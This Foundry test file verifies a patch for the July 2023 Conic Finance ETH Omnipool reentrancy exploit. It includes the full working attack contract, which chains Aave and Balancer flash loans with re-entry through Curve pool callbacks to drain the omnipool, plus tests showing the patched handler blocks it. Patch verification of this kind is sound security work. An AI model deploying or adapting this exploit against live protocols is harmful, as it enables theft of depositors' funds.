// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Conic Finance ETH Omnipool exploit (July 2023).
//
// The fix (patch/fix.diff): CurveHandlerV3.reentrancyCheck() no longer returns early for
// Curve pools whose registry coin list lacks the 0xEeee native-ETH placeholder. The
// rETH/ETH and cbETH/ETH pools list WETH, so before the fix their reentrancy lock was
// never probed. This is the change in Conic's relaunched CurveHandler.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-07-Conic_exp --match-path test/Conic_patch.sol -vv

interface IConicEthPoolP {
    function handleDepeggedCurvePool(address) external;
    function deposit(uint256 underlyingAmount, uint256 minLpReceived, bool stake) external returns (uint256);
    function withdraw(uint256 conicLpAmount, uint256 minUnderlyingReceived) external returns (uint256);
}

interface IGenericOracleV2P {
    function getUSDPrice(address) external returns (uint256);
}

interface ICurveV2P {
    function exchange(uint256 i, uint256 j, uint256 dx, uint256 min_dy) external payable returns (uint256);
    function add_liquidity(uint256[2] memory amounts, uint256 min_mint_amount) external payable returns (uint256);
    function remove_liquidity(uint256 token_amount, uint256[2] memory min_amounts, bool use_eth, address receiver)
        external;
}

interface ICurveHandlerV3P {
    function reentrancyCheck(address curvePool) external;
}

IWFTM constant WETH_TOKEN = IWFTM(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));
IERC20 constant rETH = IERC20(0xae78736Cd615f374D3085123A210448E74Fc6393);
IERC20 constant stETH = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
IERC20 constant cbETH = IERC20(0xBe9895146f7AF43049ca1c1AE358B0541Ea49704);
IERC20 constant steCRV = IERC20(0x06325440D014e39736583c165C2963BA99fAf14E);
IERC20 constant cbETH_ETH_LP = IERC20(0x5b6C539b224014A09B3388e51CaAA8e354c959C8);
IERC20 constant rETH_ETH_LP = IERC20(0x6c38cE8984a890F5e46e6dF6117C26b3F1EcfC9C);
IERC20 constant cncETH = IERC20(0x3565A68666FD3A6361F06f84637E805b727b4A47);
ICurveV2P constant rETH_ETH_Pool = ICurveV2P(0x0f3159811670c117c372428D4E69AC32325e4D0F);
ICurveV2P constant cbETH_ETH_Pool = ICurveV2P(0x5FAE7E604FC3e24fd43A72867ceBaC94c65b404A);
IBalancerVault constant Balancer = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IAaveFlashloan constant aaveV2 = IAaveFlashloan(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
IAaveFlashloan constant aaveV3 = IAaveFlashloan(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
ICurvePool constant LidoCurvePool = ICurvePool(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
IConicEthPoolP constant ConicEthPool = IConicEthPoolP(0xBb787d6243a8D450659E09ea6fD82F1C859691e9);
IGenericOracleV2P constant Oracle = IGenericOracleV2P(0x286eF89cD2DA6728FD2cb3e1d1c5766Bcea344b0);
address constant CURVE_HANDLER_V3 = 0xD775ae26F89bcd89e66485324D8830c0EF1e8B6c;
address constant CURVE_V2_IMPL = 0xa85461AFc2DEEC01bDA23b5cd267d51F765fba10;
uint256 constant CURVE_V2_IMPL_CODESIZE = 23_818;

/// The DeFiHackLabs attack from test/Conic_exp.sol (logging removed), moved into its own
/// contract so it can run against both versions.
contract ConicAttacker {
    uint256 nonce;

    function run() external {
        WETH_TOKEN.approve(address(rETH_ETH_Pool), type(uint256).max);
        WETH_TOKEN.approve(address(LidoCurvePool), type(uint256).max);
        WETH_TOKEN.approve(address(cbETH_ETH_Pool), type(uint256).max);
        WETH_TOKEN.approve(address(ConicEthPool), type(uint256).max);
        stETH.approve(address(LidoCurvePool), type(uint256).max);
        rETH.approve(address(rETH_ETH_Pool), type(uint256).max);
        cbETH.approve(address(cbETH_ETH_Pool), type(uint256).max);

        address[] memory assets = new address[](1);
        assets[0] = address(stETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 20_000 ether;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        aaveV2.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);

        sellAllTokenToWETH();
    }

    // Aave V2 flashLoan callback
    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        aaveV3.flashLoanSimple(address(this), address(cbETH), 850 ether, new bytes(0), 0);
        IERC20(assets[0]).approve(address(aaveV2), amounts[0] + premiums[0]);
        return true;
    }

    // Aave V3 flashLoan callback
    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata)
        external
        payable
        returns (bool)
    {
        address[] memory tokens = new address[](3);
        tokens[0] = address(rETH);
        tokens[1] = address(cbETH);
        tokens[2] = address(WETH_TOKEN);
        uint256[] memory amounts = new uint256[](3);
        amounts[0] = 20_550 ether;
        amounts[1] = 3000 ether;
        amounts[2] = 28_504.2 ether;
        Balancer.flashLoan(address(this), tokens, amounts, "");
        IERC20(asset).approve(address(aaveV3), premium + amount);
        return true;
    }

    // Balancer Vault flashLoan callback
    function receiveFlashLoan(
        address[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory
    ) external {
        for (uint256 i; i < 7; ++i) {
            ConicEthPool.deposit(1214 ether, 0, false);
            cbETH_ETH_Pool.exchange(1, 0, 121 ether, 0);
            rETH_ETH_Pool.exchange(1, 0, 121 ether, 0);
        }
        reenter_1();
        Oracle.getUSDPrice(address(cbETH_ETH_LP));
        reenter_2();
        Oracle.getUSDPrice(address(rETH_ETH_LP));
        reenter_3();

        rETH_ETH_Pool.exchange(0, 1, 3450 ether, 0);
        cbETH_ETH_Pool.exchange(0, 1, 850 ether, 0);
        ConicEthPool.withdraw(cncETH.balanceOf(address(this)), 0);
        WETH_TOKEN.deposit{value: address(this).balance}();
        rETH_ETH_Pool.exchange(0, 1, 1100 ether, 0);
        WETH_TOKEN.withdraw(300 ether);
        LidoCurvePool.exchange{value: 300 ether}(0, 1, 300 ether, 0);

        IERC20(tokens[0]).transfer(msg.sender, amounts[0] + feeAmounts[0]);
        IERC20(tokens[1]).transfer(msg.sender, amounts[1] + feeAmounts[1]);
        IERC20(tokens[2]).transfer(msg.sender, amounts[2] + feeAmounts[2]);
    }

    function reenter_1() internal {
        WETH_TOKEN.withdraw(20_000 ether);
        uint256[2] memory amount;
        amount[0] = 20_000 ether;
        amount[1] = stETH.balanceOf(address(this));
        LidoCurvePool.add_liquidity{value: 20_000 ether}(amount, 0);
        amount[0] = 0;
        amount[1] = 0;
        Oracle.getUSDPrice(address(steCRV));
        nonce++;
        LidoCurvePool.remove_liquidity(steCRV.balanceOf(address(this)), amount);
    }

    function reenter_2() internal {
        uint256[2] memory amount;
        WETH_TOKEN.withdraw(WETH_TOKEN.balanceOf(address(this)) - 4 ether);
        cbETH_ETH_Pool.exchange(1, 0, cbETH.balanceOf(address(this)), 0);
        amount[0] = 1.8 ether;
        amount[1] = 0;
        cbETH_ETH_Pool.add_liquidity(amount, 0);
        amount[0] = 0;
        nonce++;
        cbETH_ETH_Pool.remove_liquidity(cbETH_ETH_LP.balanceOf(address(this)), amount, true, address(this));
    }

    function reenter_3() internal {
        cbETH_ETH_Pool.exchange(0, 1, WETH_TOKEN.balanceOf(address(this)), 0);
        rETH_ETH_Pool.exchange(1, 0, rETH.balanceOf(address(this)), 0);
        uint256[2] memory amount;
        amount[0] = 2.4 ether;
        amount[1] = 0;
        rETH_ETH_Pool.add_liquidity(amount, 0);
        amount[0] = 0;
        nonce++;
        rETH_ETH_Pool.remove_liquidity(rETH_ETH_LP.balanceOf(address(this)), amount, true, address(this));
    }

    receive() external payable {
        if (msg.sender != address(WETH_TOKEN)) {
            if (nonce == 1) {
                Oracle.getUSDPrice(address(steCRV));
                ConicEthPool.handleDepeggedCurvePool(address(LidoCurvePool));
            } else if (nonce == 2) {
                Oracle.getUSDPrice(address(cbETH_ETH_LP));
                ConicEthPool.handleDepeggedCurvePool(address(cbETH_ETH_Pool));
            } else if (nonce == 3) {
                Oracle.getUSDPrice(address(rETH_ETH_LP));
                ConicEthPool.withdraw(6292 ether, 0);
                nonce++;
            }
        }
    }

    function sellAllTokenToWETH() internal {
        cbETH_ETH_Pool.exchange(1, 0, cbETH.balanceOf(address(this)), 0);
        rETH_ETH_Pool.exchange(1, 0, rETH.balanceOf(address(this)), 0);
        LidoCurvePool.exchange(1, 0, stETH.balanceOf(address(this)), 0);
        WETH_TOKEN.deposit{value: address(this).balance}();
    }
}

contract ConicPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd775ae26f89bcd89e66485324d8830c0ef1e8b6c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_740_954);
        vm.label(address(ConicEthPool), "ConicEthPool");
        vm.label(CURVE_HANDLER_V3, "CurveHandlerV3");
        vm.label(address(rETH_ETH_Pool), "rETH_ETH_Pool");
        vm.label(address(cbETH_ETH_Pool), "cbETH_ETH_Pool");
        vm.label(address(LidoCurvePool), "LidoCurvePool");
        _repairCurveV2Impl();
    }

    /// anvil_state.json stores every account's code with 1-21 trailing zero bytes past its real
    /// EXTCODESIZE (an anvil dump/load artefact). The shared Curve V2 CryptoSwap implementation
    /// behind the rETH/ETH and cbETH/ETH pools reads its WETH20 immutable at CODESIZE - 32, so
    /// the padding breaks it and the offline run reverts with "pool is not balanced" (the
    /// original testExploit fails offline for this reason). Cut the code back to its real
    /// on-chain length, 23,818 bytes (eth_getCode at the fork block; the same correction the
    /// Playground bundle applies through codeOverrides). Nothing else changes.
    function _repairCurveV2Impl() internal {
        bytes memory code = CURVE_V2_IMPL.code;
        if (code.length > CURVE_V2_IMPL_CODESIZE) {
            assembly {
                mstore(code, CURVE_V2_IMPL_CODESIZE)
            }
            vm.etch(CURVE_V2_IMPL, code);
        }
    }

    function _applyPatch() internal {
        vm.etch(CURVE_HANDLER_V3, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original handler the same attack nets ~1,724 WETH.
    function test_vulnerable_exploitDrainsOmnipool() public {
        ConicAttacker attacker = new ConicAttacker();
        uint256 supplyBefore = cncETH.totalSupply();
        attacker.run();
        uint256 profit = WETH_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: cncETH supply before", supplyBefore, 18);
        assertGt(profit, 1700 ether, "vulnerable handler should let the attacker drain the omnipool");
    }

    /// The patched handler: the over-withdrawal inside the rETH/ETH remove_liquidity callback
    /// reverts, so the whole attack reverts and the omnipool keeps its funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ConicAttacker attacker = new ConicAttacker();
        uint256 supplyBefore = cncETH.totalSupply();
        uint256 poolWethBefore = WETH_TOKEN.balanceOf(address(ConicEthPool));

        vm.expectRevert("CurveHandler: reentrant call");
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", WETH_TOKEN.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: cncETH supply after", cncETH.totalSupply(), 18);
        assertEq(WETH_TOKEN.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(cncETH.balanceOf(address(attacker)), 0, "attacker holds no cncETH");
        assertEq(cncETH.totalSupply(), supplyBefore, "cncETH supply unchanged");
        assertEq(WETH_TOKEN.balanceOf(address(ConicEthPool)), poolWethBefore, "omnipool WETH unchanged");
    }

    /// The patched handler now probes the WETH-listed pools too, and outside a callback
    /// the probe passes: an honest deposit + withdraw round trip still works.
    function test_patched_depositWithdrawStillWorks() public {
        _applyPatch();
        ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(address(rETH_ETH_Pool));
        ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(address(cbETH_ETH_Pool));
        ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(address(LidoCurvePool));

        address alice = makeAddr("alice");
        deal(address(WETH_TOKEN), alice, 100 ether);
        vm.startPrank(alice);
        WETH_TOKEN.approve(address(ConicEthPool), type(uint256).max);
        uint256 lp = ConicEthPool.deposit(100 ether, 0, false);
        assertGt(lp, 0, "deposit mints cncETH");
        assertEq(cncETH.balanceOf(alice), lp);
        uint256 got = ConicEthPool.withdraw(lp, 0);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: cncETH minted for 100 WETH", lp, 18);
        emit log_named_decimal_uint("patched: WETH back on withdraw", got, 18);
        assertEq(WETH_TOKEN.balanceOf(alice), got);
        assertGt(got, 99 ether, "honest round trip returns ~all of the deposit");
        assertEq(cncETH.balanceOf(alice), 0);
    }

    /// Control for the probe: the original handler returns early for the WETH-listed pool,
    /// so the same call from inside the remove_liquidity callback passes silently.
    function test_vulnerable_reentrancyCheckSkipsWethListedPool() public {
        Prober prober = new Prober();
        deal(address(WETH_TOKEN), address(prober), 10 ether);
        prober.probe();
        assertTrue(prober.checked(), "reentrancyCheck ran inside the callback without reverting");
    }

    /// The probe itself: inside the rETH/ETH pool's remove_liquidity ETH callback the
    /// patched handler reports reentrancy for that pool (the original returned silently).
    function test_patched_reentrancyCheckCatchesWethListedPool() public {
        _applyPatch();
        Prober prober = new Prober();
        deal(address(WETH_TOKEN), address(prober), 10 ether);
        vm.expectRevert("CurveHandler: reentrant call");
        prober.probe();
    }
}

/// Adds liquidity to the WETH-listed rETH/ETH pool and calls reentrancyCheck from inside the
/// native-ETH payout of remove_liquidity(use_eth = true).
contract Prober {
    bool inside;
    bool public checked;

    function probe() external {
        WETH_TOKEN.approve(address(rETH_ETH_Pool), type(uint256).max);
        uint256[2] memory amount;
        amount[0] = 10 ether;
        rETH_ETH_Pool.add_liquidity(amount, 0);
        amount[0] = 0;
        inside = true;
        rETH_ETH_Pool.remove_liquidity(rETH_ETH_LP.balanceOf(address(this)), amount, true, address(this));
    }

    receive() external payable {
        if (inside && msg.sender != address(WETH_TOKEN)) {
            ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(address(rETH_ETH_Pool));
            checked = true;
        }
    }
}
